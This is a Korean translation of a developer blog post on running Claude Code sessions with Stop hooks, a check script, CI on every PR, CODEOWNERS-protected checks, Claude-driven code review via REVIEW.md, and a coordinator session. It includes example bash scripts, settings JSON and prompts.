<p>이제 테스트와 앱을 시험해 볼 방법이 생겼지만, Claude가 끝났다고 말하기 전에 실제로 실행해야만 도움이 된다. 그걸 요청하는 가장 쉬운 방법은 프롬프트다. 완료가 어떤 모습인지 말하고, 여러분은 그 자리에 없었으니 실제 출력을 보여 달라고 하면 된다. <a href="https://code.claude.com/docs/en/goal"><code>/goal</code></a>을 설정할 수도 있는데, 그러면 매 턴이 끝날 때마다 모델이 Claude가 목표에 도달했는지 확인한다.</p>

<p>하지만 다시 말하지만, 프롬프트는 모델이 그렇게 한다는 보장이 아니고, 긴 세션에서는 컴팩션 후에 지시가 사라질 수 있다. 그러니 <em>반드시</em> 실행돼야 하는 검사에는 <a href="https://code.claude.com/docs/en/hooks">훅(hooks)</a>을 쓰자. 훅은 Claude Code가 특정 시점에 실행하는 스크립트일 뿐이다. 언제 실행하고 무엇을 검사할지를 여러분이 정하므로, 여기서 큰 통제력을 준다. 예를 들어 Claude가 파일을 편집할 때마다 린터를 실행하는 훅이나, Claude가 멈추려 할 때 테스트를 실행하는 훅을 설정할 수 있다.</p>

<p>그 테스트가 실패하면, Claude는 아직 무엇이 망가져 있는지 보고 돌아가서 고친다.</p>

<p class="callout"><strong>더 알아보기:</strong> 문서에서 <a href="https://code.claude.com/docs/en/goal#compare-ways-to-keep-a-session-running"><code>/goal</code>과 Stop 훅을 비교</a>하고, <a href="https://code.claude.com/docs/en/goal#write-an-effective-condition">좋은 조건을 쓰는 방법</a>을 보여 준다.</p>

<p>이 설정은 저장소의 <code>.claude/settings.json</code>에 들어가며, Claude가 멈추려 할 때마다 스크립트를 실행한다.</p>

<pre><code>{
  "hooks": {
    "Stop": [{
      "hooks": [{
        "type": "command",
        "command": "bash",
        "args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]
      }]
    }]
  }
}</code></pre>

<p>그 스크립트의 종료 코드(exit code)가 다음에 일어날 일을 결정한다.</p>

<div class="table-wrap"><table>
  <thead><tr><th>종료 코드</th><th>일어나는 일</th></tr></thead>
  <tbody>
    <tr><td>0</td><td>검사가 통과했으므로 Claude는 멈출 수 있다</td></tr>
    <tr><td>2</td><td>검사가 실패했다. Claude는 아직 멈출 수 없으므로, stderr에 있는 내용을 읽고 다시 시도한다</td></tr>
    <tr><td>1 또는 그 밖의 값</td><td>Claude Code는 검사가 아니라 훅 자체가 망가졌다고 가정한다. 여러분은 오류 알림을 받고, Claude는 다시 시도하지 않고 그냥 끝낸다</td></tr>
  </tbody>
</table></div>

<p>테스트가 실패하면 종료 코드 1로 끝나는 경우가 흔한데, Claude Code는 그걸 망가진 훅으로 취급하므로 Claude는 그냥 끝내 버린다. 그러니 그걸 직접 exit 2로 바꾸고, 무엇이 실패했는지 Claude가 볼 수 있게 출력을 stderr로 보내야 한다.</p>

<pre><code>#!/bin/bash
# .claude/hooks/on-stop.sh
cd "$CLAUDE_PROJECT_DIR" || exit 2
# If the tests fail, show Claude why and send it back
npm test &gt;&amp;2 || { echo "Tests failed"; exit 2; }</code></pre>

<figure>
  <video controls muted playsinline loop preload="metadata" src="https://woobin-the-creator.github.io/claude-blog-kr/posts/assets/rethinking-claude-code-best-practices/fig09.mp4" poster="https://woobin-the-creator.github.io/claude-blog-kr/posts/assets/rethinking-claude-code-best-practices/fig09-poster.png" aria-label="Stop 훅에서 테스트가 실패한다. exit 1이면 Claude는 테스트가 여전히 실패하는데도 그냥 계속 진행해 끝낸다. exit 2이면 Claude는 출력을 받아 계속 작업하고, 테스트가 통과해야만 끝낸다."></video>
  <figcaption>Stop 훅에서 테스트가 실패한다. exit 1이면 Claude는 테스트가 여전히 실패하는데도 그냥 계속 진행해 끝낸다. exit 2이면 Claude는 출력을 받아 계속 작업하고, 테스트가 통과해야만 끝낸다.</figcaption>
</figure>

<p>긴 세션이라면 테스트 말고도 더 검사하고 싶을 것이다. 아래 스크립트를 그대로 복사하고, 테스트·빌드·린트 명령은 <code>scripts/check.sh</code>에 넣으면 된다.</p>

<pre><code>#!/bin/bash
# .claude/hooks/on-stop.sh
# Only do this in a cloud session
[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0
cd "$CLAUDE_PROJECT_DIR" || exit 2
# Your checks pass, so Claude can stop
bash scripts/check.sh &gt;&amp;2 &amp;&amp; exit 0
# They don't, so send Claude back
echo "Checks failed"
exit 2</code></pre>

<p class="callout">(번역 참고) 스크립트 주석의 뜻: “클라우드 세션에서만 실행한다”, “검사가 통과하면 Claude는 멈출 수 있다”, “통과하지 못하면 Claude를 돌려보낸다”. 바로 위 스크립트의 주석은 “테스트가 실패하면 Claude에게 이유를 보여 주고 돌려보낸다”는 뜻이다.</p>

<p>이 스크립트는 클라우드 세션에서만 검사를 실행한다. 훅은 샌드박스 밖에서 실행되기 때문이다. 여러분의 머신에서는 테스트가 다시 모든 것에 닿을 수 있다.</p>

<p>절대 통과할 수 없는 검사가 세션을 아주 오래 붙잡아 두지 않도록, 스크립트가 세 번 시도한 뒤 포기하게 해 달라고 Claude에게 요청할 수 있다(<a href="https://claude.dev/blog/how-the-claude-code-team-thinks-about-verification/">우리 팀도 그렇게 한다</a>). 그러면 실패하는 코드가 이 훅을 통과할 수도 있다는 뜻이므로, 머지하기 전에 검사를 한 번 더 돌리는 것이 언제나 좋다.</p>

<p class="callout"><strong>해 보기:</strong> <code>/hooks</code>를 실행해 Claude Code가 훅을 인식했는지 확인하자. 예상대로 동작하지 않으면 <code>claude --debug</code>로 시작해 <a href="https://code.claude.com/docs/en/hooks#debug-hooks">로그를 읽어 보자</a>. <a href="https://code.claude.com/docs/en/hooks-guide">더 많은 예시</a>도 있다.</p>

<h3>바꿀 것</h3>

<ol>
  <li>Claude에게 <code>scripts/check.sh</code>를 쓰게 하자. Claude가 턴을 끝낼 때마다 실행되므로, 빠르게 유지하자.</li>
</ol>

<span class="prompt-label">프롬프트</span>
<pre class="prompt"><code>PR 전에 통과해야 하는 검사들로 scripts/check.sh를 써 줘. [폴더]에 있는 테스트도 포함해서. 명령은 우리 CI와 README를 보고 찾아.
이 스크립트는 Ubuntu에서, 클라우드 세션과 CI에서, 새로 클론한 상태로 실행돼. 그러니 의존성 설치와 서비스 시작은 하되, 필요할 때만 해. 모든 검사를 실행하고, 실패한 것의 짧은 목록으로 끝내고, 하나라도 실패하면 오류로 종료해.
자주 실행되니까 [2분]보다 오래 걸리는 건 빼고, 무엇을 CI로 넘겼는지 알려 줘.</code></pre>
<details class="orig-prompt"><summary>원문 프롬프트(영어)</summary>
<pre class="prompt"><code>Write scripts/check.sh with the checks that have to pass before a PR, including the tests in [folder]. Look at our CI and README for the commands.
It runs on Ubuntu, in cloud sessions and in CI, from a fresh clone. So install dependencies and start services, but only when that's needed. Run every check, end with a short list of what failed, and exit with an error if anything did.
It runs often, so leave out what takes more than [two minutes] and tell me what you left for CI.</code></pre></details>

<ol start="2">
  <li>훅과 <code>on-stop.sh</code>를 저장소에 복사하고, <code>Edit(/.claude/hooks/**)</code>, <code>Edit(/.claude/settings*.json)</code>, <code>Edit(/scripts/check.sh)</code>를 <code>deny</code> 목록에 추가하자.</li>
  <li>완료가 어떤 모습인지를 담아 <code>prompt.txt</code>에 프롬프트를 쓰자.</li>
</ol>

<span class="prompt-label">프롬프트</span>
<pre class="prompt"><code>[해야 할 일, 이유, 그리고 범위 밖인 것.]
scripts/check.sh가 통과하면 끝이야. [폴더]의 테스트도 포함해서. 그 테스트들은 작업을 확인하는 용도니까, 테스트가 다루는 경우만 맞추지 말고 진짜 문제를 해결해.
나는 자리에 없을 테니 작은 결정은 네가 내리고, 진행하면서 커밋해. 필요한 데 접근할 수 없거나 테스트가 잘못돼 보이면, 지금까지 한 걸 push하고 무엇이 막고 있는지 알려 줘.
어떻게 테스트했는지와 그 출력, 네가 내린 결정, 위험, 그리고 revert 방법을 담아 PR을 열어 줘. 머지는 나한테 맡겨.</code></pre>
<details class="orig-prompt"><summary>원문 프롬프트(영어)</summary>
<pre class="prompt"><code>[What needs to happen, why, and what's out of scope.]
You're done when scripts/check.sh passes, including the tests in [folder]. Those tests check the work, so solve the real problem and not just the cases they cover.
I won't be around, so make the small decisions yourself and commit as you go. If you can't reach something you need or a test looks wrong, push what you have and tell me what's blocking you.
Open a PR with how you tested it and the output, the decisions you made, the risk, and how to revert it. Leave the merge to me.</code></pre></details>

<ol start="4">
  <li>이제 모든 것을 커밋하고, 새 브랜치에 push한 뒤, <code>claude --cloud "$(cat prompt.txt)"</code>를 실행하면 된다. 처음에는 일부러 테스트를 하나 망가뜨려서, 훅이 Claude를 돌려보내는 걸 직접 보는 게 좋다.</li>
</ol>

<h3>알아 두면 좋은 것</h3>

<ul>
  <li>마지막 <code>echo</code>는 꼭 남겨 두자. stdout이 비어 있고 stderr에 “no such file”이라고 나오면(테스트도 그렇게 출력할 수 있다), Claude Code는 스크립트 자체가 없다고 생각한다.</li>
  <li>훅은 10분이 지나면 취소되고, 그러면 Claude는 그냥 멈출 수 있다. 그러니 검사가 더 오래 걸린다면 <code>args</code> 옆에 초 단위 <code>timeout</code>을 추가하거나, 느린 검사는 CI로 옮기자.</li>
</ul>

<h2 id="run-the-same-ci-on-every-pr">모든 PR에 같은 CI 돌리기</h2>

<p>이제 매 단계마다 우리를 필요로 하지 않는 세션이 하나 생겼으니, 자연스럽게 몇 개 더 시작할 수 있다. 세션마다 자기 머신이 있으니, 모두 같은 폴더에서 작업하는 것도 아니다.</p>

<p>하지만 여기서도, 즉 여전히 우리가 모든 세션을 시작하는 단계에서도, 갖춰 둬야 할 가장 중요한 것은 CI다. 이 모든 세션은 결국 PR을 연다. CI는 그 세션이 어떻게 설정됐든, Claude가 도중에 무엇을 하기로 했든 상관없이, 모든 PR에 같은 검사를 실행한다.</p>

<p>그리고 <a href="https://code.claude.com/docs/en/claude-code-on-the-web#auto-fix-pull-requests">auto-fix</a>를 켜면, Claude는 그런 검사 중 하나가 실패하는 것(또는 누군가 리뷰 코멘트를 남기는 것)을 보고 돌아가서 고칠 수 있다. 그래서 검사가 이미 잡았을 법한 것에 리뷰 시간을 쓰지 않게 된다.</p>

<figure>
  <video controls muted playsinline loop preload="metadata" src="https://woobin-the-creator.github.io/claude-blog-kr/posts/assets/rethinking-claude-code-best-practices/fig10.mp4" poster="https://woobin-the-creator.github.io/claude-blog-kr/posts/assets/rethinking-claude-code-best-practices/fig10-poster.png" aria-label="클라우드 세션 여섯 개가 각각 풀 리퀘스트를 열고, 모든 PR에서 같은 CI가 실행된다. 하나가 실패하자 auto-fix가 그것을 해당 세션으로 돌려보낸다. 그 뒤에는 모두 초록색이 된다."></video>
  <figcaption>클라우드 세션 여섯 개가 각각 풀 리퀘스트를 열고, 모든 PR에서 같은 CI가 실행된다. 하나가 실패하자 auto-fix가 그것을 해당 세션으로 돌려보낸다. 그 뒤에는 모두 초록색이 된다.</figcaption>
</figure>

<h3>검사를 보호하기</h3>

<p>하지만 Claude는 코드를 편집할 수 있으니, 테스트도 편집할 수 있다. Claude가 테스트를 통과시키려고 테스트를 고치는 상황이 생길 수 있다. 그런 변경이 아무도 모르게 머지되지 않도록, 어떤 파일의 변경을 누가 승인해야 하는지 정하는 CODEOWNERS 파일을 추가할 수 있다.</p>

<pre><code># .github/CODEOWNERS
/.github/            @your-org/your-team
/.claude/            @your-org/your-team
/scripts/check.sh    @your-org/your-team
/tests/acceptance/   @your-org/your-team
/package.json        @your-org/your-team
/tsconfig.json       @your-org/your-team</code></pre>

<p>이건 브랜치 규칙이 그 리뷰를 요구할 때만 머지를 막는다는 점을 기억하자. 그렇지 않으면 GitHub는 Claude가 초록색 PR을 머지하는 걸 막지 않는다.</p>

<p>CI는 Claude가 push하자마자 실행되고, 저장소의 시크릿에 접근할 수 있다. 그러니 거기에 배포 키가 있다면, 기본 브랜치만 쓸 수 있는 GitHub environment로 옮기자.</p>

<p class="callout"><strong>더 알아보기:</strong> GitHub 문서에 <a href="https://docs.github.com/en/repositories/managing-your-repositorys-settings-and-features/customizing-your-repository/about-code-owners">code owners</a>, <a href="https://docs.github.com/en/repositories/configuring-branches-and-merges-in-your-repository/managing-rulesets/about-rulesets">rulesets</a>, <a href="https://docs.github.com/en/actions/how-tos/deploy/configure-and-manage-deployments/manage-environments">environments</a>에 대한 설명이 더 있다.</p>

<h3>바꿀 것</h3>

<ol>
  <li>CI가 모든 PR에서 <code>scripts/check.sh</code>를 실행하게 하고, 그 CODEOWNERS 파일도 있어야 한다. 둘 다 Claude가 써 줄 수 있다.</li>
</ol>

<span class="prompt-label">프롬프트</span>
<pre class="prompt"><code>모든 PR에서 scripts/check.sh를 실행하는 GitHub Actions 워크플로를 추가해 줘. 느려서 빼 뒀던 검사들도 함께. 그 job을 조건 뒤에 두지 말고, 배포 시크릿은 하나도 주지 마.
그다음 무엇이 통과할지를 결정하는 모든 파일을 [팀] 소유로 해서 .github/CODEOWNERS를 써 줘. 둘 다 보여 주고, 내가 필수로 지정해야 할 job 이름을 알려 줘.</code></pre>
<details class="orig-prompt"><summary>원문 프롬프트(영어)</summary>
<pre class="prompt"><code>Add a GitHub Actions workflow that runs scripts/check.sh on every PR, plus the checks we left out because they're slow. Don't put the job behind a condition, and don't give it any deploy secrets.
Then write .github/CODEOWNERS with every file that decides what passes, owned by [team]. Show me both, and tell me the name of the job I should require.</code></pre></details>

<ol start="2">
  <li>그게 머지되면, PR, CI job, code owner의 리뷰를 필수로 요구해 기본 브랜치를 보호할 수 있다. Claude는 여러분으로서 push하므로, 이 규칙이 관리자(admin)에게도 적용되게 하자. 혼자 작업한다면 자기 PR을 승인할 수 없으니, 머지가 저절로 배포로 이어지지 않는 한 리뷰는 건너뛰어도 된다.</li>
  <li>제대로 동작하는지 확인하려면, 실패하는 테스트가 있는 PR을 열어서 정말 머지할 수 없는지 보자.</li>
  <li>auto-fix는 PR별로 <strong>Changes</strong> 카드의 ⋯ 메뉴에서 켜거나, 그 브랜치에서 <code>/autofix-pr</code>로 켤 수 있다. 단, 여러분의 저장소에서 코멘트가 배포를 시작할 수 있다면 켜지 말자.</li>
</ol>

<h3>알아 두면 좋은 것</h3>

<ul>
  <li>그 김에 최신 브랜치 요구(require an up-to-date branch), 새 커밋이 들어오면 승인 해제(dismiss approvals), 그리고 우회 목록(bypass list)에서 자신을 빼는 것도 설정하자. 배포하는 다른 모든 브랜치도 마찬가지다.</li>
  <li>쓰기 권한이 있는 사람은 누구나 상태(status)를 설정할 수 있으니, job을 이름으로 필수 지정하고 GitHub Actions에 고정(pin)하자. 건너뛴(skipped) job도 통과로 치니, 조건 뒤에 두지 말자.</li>
  <li>auto-fix는 여러분의 GitHub 계정으로 코멘트에 답한다. 다만 Claude Code가 썼다고 표시는 한다.</li>
  <li>비공개 저장소라면 브랜치 규칙, code owners, environments를 쓰려면 유료 GitHub 플랜이 필요하다.</li>
</ul>

<h2 id="let-claude-review-every-pr-first">모든 PR은 Claude가 먼저 리뷰하게 하기</h2>

<p>하지만 CI는 여러분이 검사를 써 둔 것만 잡는다. 나머지는 예전에는 우리가 직접 리뷰했지만, 수십 개 세션에서 나오는 모든 줄을 읽을 수 있는 사람은 없다.</p>

<p><a href="https://claude.dev/blog/solving-code-review-at-anthropic/">우리 팀에서는</a> 모든 PR을 Claude가 먼저 리뷰한다. 코드를 쓴 세션과는 다른 세션이라 새로운 맥락으로 들어오고, 별도의 에이전트 그룹이 찾아낸 버그 하나하나를 다시 확인한다.</p>

<figure>
  <video controls muted playsinline loop preload="metadata" src="https://woobin-the-creator.github.io/claude-blog-kr/posts/assets/rethinking-claude-code-best-practices/fig11.mp4" poster="https://woobin-the-creator.github.io/claude-blog-kr/posts/assets/rethinking-claude-code-best-practices/fig11-poster.png" aria-label="풀 리퀘스트 세 개가 CI를 통과한다. 새로운 Claude가 각각을 리뷰하다 auth 마이그레이션에서 버그를 찾고, 그 PR은 돌아가서 수정된다. 그 뒤 문서 변경은 사람 없이 머지되고, 불안정한 테스트 수정에는 한 사람이, auth 마이그레이션에는 두 사람이 필요하다."></video>
  <figcaption>풀 리퀘스트 세 개가 CI를 통과한다. 새로운 Claude가 각각을 리뷰하다 auth 마이그레이션에서 버그를 찾고, 그 PR은 돌아가서 수정된다. 그 뒤 문서 변경은 사람 없이 머지되고, 불안정한 테스트 수정에는 한 사람이, auth 마이그레이션에는 두 사람이 필요하다.</figcaption>
</figure>

<p>그러니 여러분의 저장소라면, 신뢰할 수 있는 작성자에 대해 이런 모습이 될 수 있다.</p>

<div class="table-wrap"><table>
  <thead><tr><th>시점</th><th>일어나는 일</th><th>설정 방법</th></tr></thead>
  <tbody>
    <tr><td>PR 전</td><td>Claude가 검사와 앱을 실행하고, diff가 새로운 리뷰를 받는다</td><td><code>scripts/check.sh</code>, <code>verify</code>, <code>/code-review</code></td></tr>
    <tr><td>PR에서</td><td>Claude가 버그를 찾아 해당 줄에 코멘트한다</td><td><a href="https://code.claude.com/docs/en/code-review">Code Review</a> 또는 <a href="https://code.claude.com/docs/en/github-actions">GitHub Action</a></td></tr>
    <tr><td>보안</td><td>보안만 보는 별도 리뷰</td><td><code>/security-review</code> 또는 <a href="https://support.claude.com/en/articles/11932705-automated-security-reviews-in-claude-code">Action</a>(신뢰하는 PR에 대해)</td></tr>
    <tr><td>발견 사항</td><td>수정되거나, 이유와 함께 닫힌다</td><td>auto-fix 또는 <code>/ship</code>, 그리고 브랜치 규칙</td></tr>
    <tr><td>승인</td><td>아무도 안 하거나, 한 사람 또는 두 사람</td><td>브랜치 규칙과 code owners</td></tr>
  </tbody>
</table></div>

<p class="callout"><strong>해 보기:</strong> 어떤 플랜에서든 지금 작업 중인 브랜치에서 <code>/code-review</code>를 실행해 볼 수 있다. 문서에서 <a href="https://code.claude.com/docs/en/code-review#compare-ways-to-get-a-review">여러 리뷰어를 비교</a>해 볼 수도 있다.</p>

<h3>리뷰어에게 무엇이 중요한지 알려 주기</h3>

<p>그 리뷰어는 아직 여러분의 코드에서 무엇이 중요한지 모르므로, <a href="https://code.claude.com/docs/en/code-review-customize"><code>REVIEW.md</code></a>로 알려 줄 수 있다. 코드를 소유한 사람이 써야 하고, 길 필요는 전혀 없다.</p>

<pre><code># Review instructions
Failure in this repo means [the worst thing a bug can cause here,
like "someone sees another user's data"]. That's always Important.
- A claim about behavior needs a file and a line as evidence.
- If a bug is part of a pattern, say so, so every case gets fixed.
- When [this part] changes, check [what broke there last time].
- Skip lockfiles, generated code, and anything CI already checks.
- Style and naming are a Nit. Report five of those at most.</code></pre>

<p class="callout">(번역 참고) 위 예시의 뜻: 이 저장소에서 실패란 [버그가 여기서 일으킬 수 있는 최악의 일, 예컨대 “누군가 다른 사용자의 데이터를 본다”]를 뜻하며, 그건 항상 Important다. 동작에 대한 주장에는 증거로 파일과 줄 번호가 필요하다. 버그가 어떤 패턴의 일부라면 그렇다고 말해서 모든 경우가 고쳐지게 한다. [이 부분]이 바뀌면 [지난번에 거기서 깨졌던 것]을 확인한다. lockfile, 생성된 코드, CI가 이미 검사하는 것은 건너뛴다. 스타일과 이름은 Nit이며, 최대 다섯 개만 보고한다.</p>

<p>마지막 줄은 꼭 남겨 두자. 사람은 nit을 그냥 무시할 수 있지만 Claude는 가서 고치므로, 커밋이 하나 더 생기고, 리뷰가 또 돌고, 그런 식으로 계속된다. 우리 PR 하나는 밤사이에 리뷰와 수정을 <a href="https://claude.dev/blog/solving-code-review-at-anthropic/">쉰 번 넘게 오갔다</a>.</p>

<p class="callout"><strong>유의할 점:</strong> 이제 Code Review는 PR을 다시 리뷰할 때 바뀐 부분에 집중한다. 자체 리뷰어를 설정한다면, 똑같이 하게 하고 라운드 수를 제한하자.</p>

<h3>무엇을 직접 리뷰할지 정하기</h3>

<p>여전히 얼마나 직접 리뷰할지는 위험도에 달려 있다. 우리 팀에서는 신뢰할 수 있는 작성자에 대해 이렇게 한다.</p>

<div class="table-wrap"><table>
  <thead><tr><th>변경</th><th>리뷰하는 사람 수</th></tr></thead>
  <tbody>
    <tr><td>문서나 문구 같은 작은 변경</td><td>없음. 자동 리뷰와 보안 검사가 초록색이면 된다</td></tr>
    <tr><td>일반적인 제품 변경</td><td>한 명. 프롬프트를 준 사람이어도 된다</td></tr>
    <tr><td>가장 위험한 변경</td><td>두 명</td></tr>
  </tbody>
</table></div>

<p>어느 쪽인지를 작성자가 고르게 해서는 안 된다. 그러면 위험한 변경이 그 리뷰를 건너뛸 수 있기 때문이다. 그러니 위험한 경로도 CODEOWNERS에 나열하자.</p>

<p class="callout"><strong>해 보기:</strong> 최근 머지된 PR 열 개를 살펴보고, 각각이 이 세 가지 중 어디에 해당할지 보자. 가장 위험한 PR들에 있던 파일이 그 목록의 좋은 출발점이다.</p>

<p>PR을 별개의 일 세 가지로 생각하면 도움이 된다. Claude는 세 가지 모두를 도울 수 있지만, 이상적으로는 코드를 쓴 에이전트가 자기 작업을 리뷰하거나 승인하지 않기를 바랄 것이다. 그러니 이렇게 나누자.</p>

<ol>
  <li><strong>새로운 에이전트가 문제를 찾는다.</strong> 코드를 쓰지 않았기 때문이다.</li>
  <li><strong>PR을 작업 중인 에이전트가 고친다.</strong> 맥락을 갖고 있기 때문이다.</li>
  <li><strong>여러분의 규칙이 PR의 머지 여부를 정한다.</strong> 그 PR이 생기기 전에 여러분이 써 둔 것이기 때문이다.</li>
</ol>

<h3>PR을 연 뒤에 돌아오는 것 처리하기</h3>

<p>이 모든 것을 갖춰도, PR을 연 뒤의 그 부분은 여전히 남는다. 검사가 실패하거나 리뷰가 들어오면 누군가 거기로 돌아가야 한다. 그러니 여러분의 머신에서 작업하고 있다면, 변경을 마쳤을 때 그냥 <code>/ship</code>을 실행하면 된다.</p>

<p>그러면 Claude가 PR을 열고, <code>/code-review</code>로 리뷰하고, 실패한 검사·머지 충돌·팀의 코멘트처럼 돌아오는 것을 처리한다. 다만 여러분 자신의 세션에서 그렇게 하므로, 노트북이 깨어 있어야 하고 그 브랜치에 계속 있어야 한다. 그리고 실제로 무엇이 머지될 수 있는지는 여전히 브랜치 규칙이 정하므로, 그 부분은 바뀌지 않는다.</p>

<p>팀 전체에 이걸 적용하고 싶다면, 관리자가 GitHub 저장소에 <a href="https://code.claude.com/docs/en/claude-ship">Claude Ship</a>을 켤 수도 있다. Claude Ship은 같은 세 가지 일을 다룬다. Code Review가 문제를 찾고, PR Steward(베타)가 처리하며(승인이나 머지는 하지 않도록 설계되어 있다), Claude Approvals(베타)가 저장소의 정책 파일을 바탕으로 승인할 수 있다.</p>

<p class="callout"><strong>유의할 점:</strong> 이 기능은 Team과 Enterprise용이며, PR Steward와 Approvals는 베타다. Ship은 토큰 단위로 과금되므로 먼저 지출 한도를 설정하자. Approvals는 observe 모드로 시작해서, 무언가를 승인하게 하기 전에 무엇을 할지 먼저 보고, 그 정책 파일도 CODEOWNERS에 넣자. 정책의 규칙 중 하나가 Code Review를 지정하는지 꼭 확인하자. 그렇지 않으면 자동 리뷰가 멈춘다. 정책이 Claude의 리뷰를 쓴다면, 그 리뷰는 observe 모드에서도 과금된다.</p>

<h3>바꿀 것</h3>

<ol>
  <li>저장소 하나에서 리뷰어로 시작하면 된다. GitHub Action이 쉬운 방법이니, <code>/install-github-app</code>을 실행하고 리뷰 워크플로를 고르자. 이렇게 하면 토큰이 저장소 시크릿으로 저장되므로, 다른 CI 시크릿만큼 노출된다. Team이나 Enterprise라면 Owner가 대신 Code Review를 켤 수 있는데, 사용량 크레딧으로 과금되므로 지출 한도를 설정하자.</li>
  <li>그다음 <code>REVIEW.md</code>를 머지하고 CODEOWNERS에 추가하자. Claude의 리뷰는 그 자체로 머지를 막지 않으므로, 모든 대화(conversation)가 해결되어야 한다는 조건도 걸자.</li>
  <li>큰 변경이라면 PR을 열기 전에도 리뷰를 받을 수 있다. 플랜 사용량을 더 쓰므로 작은 변경에는 그만한 가치가 없다. <code>prompt.txt</code>에 이걸 추가하면 된다.</li>
</ol>

<span class="prompt-label">프롬프트</span>
<pre class="prompt"><code>PR을 열기 전에 서브에이전트 하나에게 작업과 diff를 주고, 기본 브랜치에 있는 REVIEW.md를 기준으로 찾은 걸 전부 보고하게 해. 그다음 또 하나에게 그 발견 사항을 코드와 대조해 확인하게 해.
유효한 것은 고치고, 나머지는 이유와 함께 PR에 나열해. 한 라운드면 충분해.</code></pre>
<details class="orig-prompt"><summary>원문 프롬프트(영어)</summary>
<pre class="prompt"><code>Before you open the PR, give one subagent the task and the diff, and have it report everything it finds using the REVIEW.md on our default branch. Then have one more check those findings against the code.
Fix the ones that hold up, and list the rest in the PR with the reason. One round is enough.</code></pre></details>

<ol start="4">
  <li>그래도 어떤 버그는 빠져나갈 테니, 몇 주마다 Claude에게 그런 버그를 규칙으로 바꾸게 할 수 있다. 이건 여러분의 머신에서 실행해야 한다. 클라우드에서는 <code>gh pr</code>이 작동하지 않기 때문이다.</li>
</ol>

<span class="prompt-label">프롬프트</span>
<pre class="prompt"><code>같은 버그가 두 번 빠져나가는 걸 막고 싶어. gh로 최근 머지된 PR 50개의 리뷰 코멘트와 revert를 살펴보고, 그중 적어도 두 개에서 나온 문제를 찾아 줘.
CI나 REVIEW.md가 아직 다루지 않는 문제마다 테스트나 린트 규칙을 제안하고, 그걸로 잡을 수 없다면 REVIEW.md에 넣을 한 줄을 제안해 줘. 해당 PR을 링크하고, 지금은 목록만 줘.</code></pre>
<details class="orig-prompt"><summary>원문 프롬프트(영어)</summary>
<pre class="prompt"><code>I want to stop the same bugs from getting through twice. Use gh to go through the review comments and reverts on our last 50 merged PRs, and find the problems that came up in at least two of them.
For each one that CI or REVIEW.md doesn't cover yet, propose a test or a lint rule, or one line for REVIEW.md if those can't catch it. Link the PRs, and just give me the list for now.</code></pre></details>

<h3>알아 두면 좋은 것</h3>

<ul>
  <li>이 리뷰어들 중 Code Review와 <code>/code-review</code>는 <code>REVIEW.md</code>를 알아서 읽는다(머지된 버전을 읽으므로, PR이 자기 규칙을 바꿀 수 없다). Action은 읽지 않는다. Code Review에서 nit 수 제한처럼 덜 엄격하게 만드는 줄은 기본 브랜치가 보호되어 있을 때만 적용된다(ruleset은 업데이트를 제한하거나, 새 커밋이 들어오면 해제되거나 마지막 push 이후에 이뤄져야 하는 승인을 요구할 때만 보호로 친다).</li>
  <li>Claude는 여러분으로서 대화를 해결(resolve) 처리할 수도 있으니, 수정 없이 닫힌 대화는 읽어 보는 게 좋다.</li>
  <li><code>/ship</code>이 보이지 않으면 먼저 Claude Code를 업데이트하자. 일반 Claude Code 사용량으로 계산되며, Approvals는 포함되지 않는다. PR이 이미 열려 있다면 <code>/steward</code>가 지켜보는 부분만 한다. <code>/ship</code>은 대기 중인 변경도 커밋하고(공개 저장소에서는 아님) 여러분으로서 테스트를 실행하므로, 먼저 <code>git status</code>를 확인하고, 머지할 수 있는 모든 사람을 신뢰하는 곳에서만 쓰자.</li>
</ul>

<h2 id="let-one-session-start-the-others">세션 하나가 다른 세션들을 시작하게 하기</h2>

<p class="part">4부 중 4부: 조율</p>

<p>여러분이 여전히 직접 하는 일이 하나 더 있는데, 바로 이 모든 세션을 시작하는 일이다. 이것만으로도 이미 꽤 좋은 상태다. 무엇을 시작할지, 언제 작업을 끝났다고 할지는 여전히 여러분이 완전히 통제한다.</p>

<p>달라진 또 한 가지는, 그 세션들을 전부 직접 시작할 필요도 없다는 것이다. 대신 사실상 조율자(orchestrator) 역할만 하는 메인 세션을 하나 둔다. 무엇을 해야 하는지 말하면, 메인 세션이 그걸 나누고, 작업마다 다른 세션을 시작하고, 돌아오는 것을 추적한다. 그래서 세션 여덟 개와 대화하는 대신 하나와 대화하게 된다.</p>

<figure>
  <video controls muted playsinline loop preload="metadata" src="https://woobin-the-creator.github.io/claude-blog-kr/posts/assets/rethinking-claude-code-best-practices/fig12.mp4" poster="https://woobin-the-creator.github.io/claude-blog-kr/posts/assets/rethinking-claude-code-best-practices/fig12-poster.png" aria-label="메인 세션에 해야 할 일 네 가지를 말한다. 메인 세션은 각각에 대해 스레드를 시작하고, auth 마이그레이션은 끝나지 않았으니 돌려보내며, 스레드들의 풀 리퀘스트는 모두 CI를 거치고, 여러분은 나온 결과를 리뷰한다."></video>
  <figcaption>메인 세션에 해야 할 일 네 가지를 말한다. 메인 세션은 각각에 대해 스레드를 시작하고, auth 마이그레이션은 끝나지 않았으니 돌려보내며, 스레드들의 풀 리퀘스트는 모두 CI를 거치고, 여러분은 나온 결과를 리뷰한다.</figcaption>
</figure>

<p>이건 이미 <a href="https://code.claude.com/docs/en/claude-projects">Claude Code Projects</a> 같은 곳에서 볼 수 있다. 거기서는 메인 세션을 <strong>코디네이터(coordinator)</strong>라고 부르고, 코디네이터가 작업마다 <strong>스레드(thread)</strong>를 시작한다. 기본적으로 스레드는 클라우드의 자체 머신에서 실행되고, 준비되면 보고하고, 자기 PR을 계속 지켜본다. 메인 세션은 모든 단계가 아니라 그 보고를 본다.</p>

<p class="callout"><strong>유의할 점:</strong> Projects는 베타이며 아직 순차 배포 중이다. 아직 없다면 <a href="https://claude.com/form/projects">대기자 명단에 등록</a>하거나(Team과 Enterprise에서는 Owner에게 켜 달라고 요청), 그냥 작업마다 <code>claude --cloud</code>를 한 번씩 실행하면 된다. deny 규칙과 훅은 거기서도 작동한다. 다만 여러분이 여전히 직접 메인 세션 역할을 하는 셈이다.</p>

<p>이런 설정에서는 세션마다 프롬프트를 쓰는 일도 멈추게 된다. 여기서 일이 어떻게 진행되는지를 한 번 적어 두면, 그 뒤로는 무엇을 해야 하는지와 Claude가 코드에서 알 수 없는 것만 말하면 된다. 예를 들면 이렇다.</p>

<span class="prompt-label">프롬프트</span>
